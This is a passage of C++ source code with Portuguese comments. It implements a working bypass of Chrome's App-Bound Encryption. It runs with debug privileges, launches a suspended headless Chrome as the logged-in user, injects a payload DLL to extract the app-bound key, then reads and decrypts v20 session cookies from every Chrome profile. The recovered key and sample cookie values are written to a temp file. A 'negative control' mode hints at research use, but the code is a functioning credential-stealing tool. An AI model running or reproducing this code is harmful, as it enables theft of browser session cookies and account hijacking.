        *erro = "DuplicateTokenEx " + std::to_string(GetLastError());
        CloseHandle(token);
        return false;
    }
    CloseHandle(token);

    STARTUPINFOW si{};
    si.cb = sizeof(si);
    std::vector<wchar_t> cmdline(cmd.begin(), cmd.end());
    cmdline.push_back(0);
    const BOOL ok = CreateProcessWithTokenW(primary, LOGON_WITH_PROFILE, exe.c_str(),
                                            cmdline.data(),
                                            CREATE_SUSPENDED | CREATE_NO_WINDOW,
                                            nullptr, nullptr, &si, pi);
    if (!ok) {
        *erro = "CreateProcessWithTokenW " + std::to_string(GetLastError());
        CloseHandle(primary);
        return false;
    }
    CloseHandle(primary);
    return true;
}

}  // namespace

int main(int argc, char** argv) {
    setvbuf(stdout, nullptr, _IONBF, 0);
    enable_privilege(L"SeDebugPrivilege");
    Ntdll api = load_ntdll();

    wchar_t local[MAX_PATH] = {};
    GetEnvironmentVariableW(L"LOCALAPPDATA", local, MAX_PATH);
    const std::wstring user_data = std::wstring(local) + L"\\Google\\Chrome\\User Data";
    const std::wstring local_state = user_data + L"\\Local State";

    std::string modo = argc > 1 ? argv[1] : "all";

    if (modo == "before" || modo == "all") {
        std::string json = read_file_utf8(local_state);
        std::vector<unsigned char> blob;
        if (!extract_blob(json, blob)) {
            std::printf("{\"before\":{\"ok\":false,\"erro\":\"sem app_bound_encrypted_key\"}}\n");
            if (modo == "all") return 4;
        } else {
            DiretoResultado r = chamada_direta(blob);
            std::printf("{\"before\":{\"ok\":%s,\"hr\":\"0x%08lx\",\"com\":\"0x%08lx\","
                        "\"blob\":%zu}}\n",
                        SUCCEEDED(r.hr) ? "true" : "false",
                        static_cast<unsigned long>(r.hr),
                        static_cast<unsigned long>(r.com), blob.size());
            if (SUCCEEDED(r.hr)) {
                std::printf("  AVISO: chamada direta NAO foi recusada; o controle "
                            "negativo nao vale neste host\n");
            }
        }
    }

    std::string chave_hex;
    if (modo == "inject" || modo == "all") {
        wchar_t temp[MAX_PATH] = {};
        GetTempPathW(MAX_PATH, temp);
        const std::wstring result_path = std::wstring(temp) + L"2p_abe_key.json";
        DeleteFileW(result_path.c_str());

        const std::wstring chrome = chrome_exe();
        if (chrome.empty()) {
            std::printf("{\"inject\":{\"ok\":false,\"erro\":\"chrome nao encontrado\"}}\n");
            return 5;
        }
        wchar_t dll_full[MAX_PATH] = {};
        GetModuleFileNameW(nullptr, dll_full, MAX_PATH);
        std::wstring aqui(dll_full);
        aqui = aqui.substr(0, aqui.find_last_of(L"\\") + 1);
        const std::wstring dll = aqui + L"abe_payload.dll";

        // perfil descartavel: nao toca no perfil real; o blob vem do Local State
        // real e e o payload que le.
        const std::wstring prof = std::wstring(temp) + L"2p_abe_prof_" +
                                  std::to_wstring(GetCurrentProcessId());
        CreateDirectoryW(prof.c_str(), nullptr);

        const std::wstring cmd = L"\"" + chrome + L"\" --user-data-dir=\"" + prof +
                                 L"\" --no-first-run --no-default-browser-check "
                                 L"--headless=new --disable-gpu --disable-breakpad "
                                 L"--disable-crash-reporter --disable-component-update "
                                 L"about:blank";
        STARTUPINFOW si{};
        si.cb = sizeof(si);
        PROCESS_INFORMATION pi{};
        std::string launch_err;
        if (!create_as_shell_user(chrome, cmd, &pi, &launch_err)) {
            std::printf("{\"inject\":{\"ok\":false,\"erro\":\"%s\"}}\n",
                        launch_err.c_str());
            return 6;
        }
        HANDLE job = CreateJobObjectW(nullptr, nullptr);
        JOBOBJECT_EXTENDED_LIMIT_INFORMATION limit{};
        limit.BasicLimitInformation.LimitFlags = JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE;
        SetInformationJobObject(job, JobObjectExtendedLimitInformation, &limit,
                                sizeof(limit));
        AssignProcessToJobObject(job, pi.hProcess);

        // O processo nasce suspenso, mas o loader (kernel32) so inicializa
        // quando a thread primaria roda. Retoma por 400 ms, deixa o loader
        // montar as DLLs e injeta: a injecao continua antes de o chrome
        // executar qualquer logica de navegador util.
        ResumeThread(pi.hThread);
        Sleep(400);
        if (WaitForSingleObject(pi.hProcess, 0) == WAIT_OBJECT_0) {
            DWORD code = 0;
            GetExitCodeProcess(pi.hProcess, &code);
            std::printf("{\"inject\":{\"ok\":false,\"erro\":\"chrome saiu cedo 0x%lx\"}}\n",
                        code);
            TerminateJobObject(job, 0);
            CloseHandle(job);
            CloseHandle(pi.hThread);
            CloseHandle(pi.hProcess);
            return 10;
        }

        std::string erro;
        const bool injetou = inject_loadlibrary(pi.dwProcessId, dll, &erro);
        std::string linha = "{\"inject\":{\"pid\":" + std::to_string(pi.dwProcessId) +
                            ",\"injetou\":" + (injetou ? "true" : "false");
        if (!erro.empty()) linha += ",\"erro\":\"" + erro + "\"";
        linha += "}}";
        std::printf("%s\n", linha.c_str());

        std::string resultado;
        const bool respondeu = wait_result(result_path, resultado, 20000);
        TerminateJobObject(job, 0);
        CloseHandle(job);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        if (respondeu) {
            std::printf("{\"payload\":%s}\n", resultado.c_str());
            const size_t p = resultado.find("\"key\":\"");
            if (p != std::string::npos) {
                const size_t ini = p + 7;
                const size_t fim = resultado.find('"', ini);
                if (fim != std::string::npos) chave_hex = resultado.substr(ini, fim - ini);
            }
        } else {
            std::printf("{\"payload\":{\"ok\":false,\"erro\":\"sem resposta do payload\"}}\n");
        }
        std::wstring limpar = prof;
        // deixa a pasta para inspecao se falhou; remove se tudo certo
        if (!chave_hex.empty()) {
            std::wstring comando = L"cmd /c rmdir /s /q \"" + limpar + L"\"";
            _wsystem(comando.c_str());
        }
    }

    if (modo == "decrypt" || modo == "all") {
        if (chave_hex.empty() && argc > 2) chave_hex = argv[2];
        if (chave_hex.size() != 64) {
            std::printf("{\"decrypt\":{\"ok\":false,\"erro\":\"sem chave de 32 bytes\"}}\n");
            return 7;
        }
        std::vector<unsigned char> chave = hex_decode(chave_hex);
        if (chave.size() != 32) {
            std::printf("{\"decrypt\":{\"ok\":false,\"erro\":\"chave invalida\"}}\n");
            return 8;
        }
        Sqlite sql = load_sqlite();
        if (!sql.open_v2) {
            std::printf("{\"decrypt\":{\"ok\":false,\"erro\":\"winsqlite3 ausente\"}}\n");
            return 9;
        }
        std::vector<std::string> partes;
        size_t total_geral = 0, decifrados_geral = 0, header_geral = 0;
        for (const std::wstring& dir : perfis(user_data)) {
            Perfil p{};
            p.nome = dir.substr(dir.find_last_of(L'\\') + 1);
            p.cookies = dir + L"\\Network\\Cookies";
            std::wstring origem;
            auto dados = read_locked(api, p.cookies, &origem);
            if (dados.empty()) {
                std::printf("  perfil %ls: leitura falhou\n", p.nome.c_str());
                continue;
            }
            wchar_t snap[MAX_PATH] = {};
            GetTempPathW(MAX_PATH, snap);
            std::wstring snap_path = std::wstring(snap) + L"2p_snap_" + p.nome + L".db";
            {
                HANDLE f = CreateFileW(snap_path.c_str(), GENERIC_WRITE, 0, nullptr,
                                       CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
                if (f == INVALID_HANDLE_VALUE) continue;
                DWORD written = 0;
                WriteFile(f, dados.data(), static_cast<DWORD>(dados.size()), &written,
                          nullptr);
                CloseHandle(f);
            }
            void* db = nullptr;
            const std::string utf8 = narrow(snap_path.c_str());
            if (sql.open_v2(utf8.c_str(), &db, 1 /*READONLY*/, nullptr) != 0 || !db) {
                if (db) sql.close(db);
                DeleteFileW(snap_path.c_str());
                continue;
            }
            void* stmt = nullptr;
            if (sql.prepare(db,
                            "SELECT host_key, name, encrypted_value FROM cookies", -1,
                            &stmt, nullptr) != 0) {
                sql.close(db);
                DeleteFileW(snap_path.c_str());
                continue;
            }
            while (sql.step(stmt) == 100) {
                ++p.total;
                const char* host = reinterpret_cast<const char*>(sql.col_text(stmt, 0));
                const void* blob = sql.col_blob(stmt, 2);
                const int blob_n = sql.col_bytes(stmt, 2);
                if (!host || !blob || blob_n <= 0) continue;
                const auto* bytes = static_cast<const unsigned char*>(blob);
                if (blob_n >= 3 && bytes[0] == 'v' && bytes[1] == '2' && bytes[2] == '0') {
                    ++p.v20;
                    std::vector<unsigned char> plain;
                    if (aes_gcm_decrypt(chave, bytes, static_cast<size_t>(blob_n), plain)) {
                        ++p.decifrados;
                        const std::string host_text(host);
                        const auto expect = sha256(host_text);
                        if (plain.size() >= 32 &&
                            memcmp(plain.data(), expect.data(), 32) == 0) {
                            ++p.header_ok;
                        }
                        if (p.exemplos.size() < 5) {
                            const char* nome = reinterpret_cast<const char*>(
                                sql.col_text(stmt, 1));
                            std::string val;
                            if (plain.size() > 32) val.assign(
                                reinterpret_cast<const char*>(plain.data() + 32),
                                plain.size() - 32);
                            p.exemplos.push_back(
                                "{\"host\":\"" + json_escape(host_text) +
                                "\",\"name\":\"" + json_escape(nome ? nome : "") +
                                "\",\"valor\":\"" + json_escape(val) + "\"}");
                        }
                    }
                }
            }
            sql.finalize(stmt);
            sql.close(db);
            DeleteFileW(snap_path.c_str());
            total_geral += p.total;
            decifrados_geral += p.decifrados;
            header_geral += p.header_ok;

            std::string exemplos;
            for (size_t i = 0; i < p.exemplos.size(); ++i) {
                if (i) exemplos += ",";
                exemplos += p.exemplos[i];
            }
            partes.push_back(
                "{\"perfil\":\"" + json_escape(narrow(p.nome.c_str())) + "\"," +
                "\"origem\":\"" + json_escape(narrow(origem.c_str())) + "\"," +
                "\"total\":" + std::to_string(p.total) + ",\"v20\":" +
                std::to_string(p.v20) + ",\"decifrados\":" +
                std::to_string(p.decifrados) + ",\"header_sha256\":" +
                std::to_string(p.header_ok) + ",\"exemplos\":[" + exemplos + "]}");
        }
        std::string relatorio = "{\"decrypt\":{\"ok\":" +
            std::string(decifrados_geral > 0 ? "true" : "false") + ",\"chave\":\"" +
            chave_hex + "\",\"total\":" + std::to_string(total_geral) +
            ",\"decifrados\":" + std::to_string(decifrados_geral) +
            ",\"header_sha256\":" + std::to_string(header_geral) + ",\"perfis\":[" ;
        for (size_t i = 0; i < partes.size(); ++i) {
            if (i) relatorio += ",";
            relatorio += partes[i];
        }
        relatorio += "]}}\n";
        std::printf("%s", relatorio.c_str());

        wchar_t out[MAX_PATH] = {};
        GetTempPathW(MAX_PATH, out);
        std::wstring out_path = std::wstring(out) + L"2p_abe_cookies.json";
        HANDLE f = CreateFileW(out_path.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS,
                               FILE_ATTRIBUTE_NORMAL, nullptr);
        if (f != INVALID_HANDLE_VALUE) {
            DWORD written = 0;
            WriteFile(f, relatorio.data(), static_cast<DWORD>(relatorio.size()), &written,
                      nullptr);
            CloseHandle(f);
        }
    }
    return 0;
}
